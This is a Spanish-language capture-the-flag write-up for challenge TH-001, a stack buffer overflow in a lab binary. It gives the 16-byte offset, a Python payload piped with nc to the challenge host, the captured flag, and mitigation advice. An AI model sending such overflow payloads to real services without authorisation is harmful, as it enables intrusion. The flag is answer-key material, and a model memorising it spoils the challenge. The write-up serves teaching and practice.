# Tropical Hunters CTF — TH-001: Stack-based Buffer Overflow

> **Estado:** COMPLETADO  
> **Categoría:** Binary Exploitation  
> **Técnica:** Stack-based Buffer Overflow — Technique 1  
> **Servicio:** chals.tropicalhunters.com:9002

## 1. Objetivo

Superar la validación del programa mediante un desbordamiento controlado del búfer de entrada y obtener la bandera del reto.

## 2. Análisis del binario

El archivo original es un ejecutable ELF para Linux x86-64. El análisis realizado identificó:

- NX activo.
- PIE desactivado.
- Stack canary ausente.
- El desplazamiento desde el inicio del búfer hasta el valor de control es de 16 bytes.
- El programa compara el DWORD de control con 0x44434241.

El valor hexadecimal 0x44434241 corresponde a los bytes ABCD en orden little-endian.

## 3. Payload utilizado

~~~python
import sys
sys.stdout.buffer.write(b"A" * 16 + b"ABCD")
~~~

Comando de ejecución:

~~~bash
python3 -c 'import sys; sys.stdout.buffer.write(b"A"*16 + b"ABCD")' | nc chals.tropicalhunters.com 9002
~~~

## 4. Evidencia y resultado

La ejecución devolvió la siguiente bandera:

~~~text
TH{FDSm1af2921WSINb1a3EwFQE}
~~~

**Resultado:** reto completado y bandera confirmada por el servicio.

## 5. Aprendizajes

- Reconocer un desbordamiento de búfer en la pila.
- Determinar el desplazamiento hasta el dato de control.
- Considerar el orden little-endian al construir el valor que se compara.
- Validar el payload directamente contra el servicio del laboratorio.

## 6. Mitigación

- Validar la longitud de los datos antes de copiarlos o leerlos en un búfer.
- Utilizar funciones y patrones de entrada con límites explícitos.
- Compilar con stack canaries, PIE, NX y fortificación de biblioteca cuando estén disponibles.
- Revisar el manejo de memoria y activar advertencias estrictas del compilador.

## 7. Archivo del reto

El archivo challenge de esta carpeta es el binario original utilizado para el análisis y la resolución de TH-001.
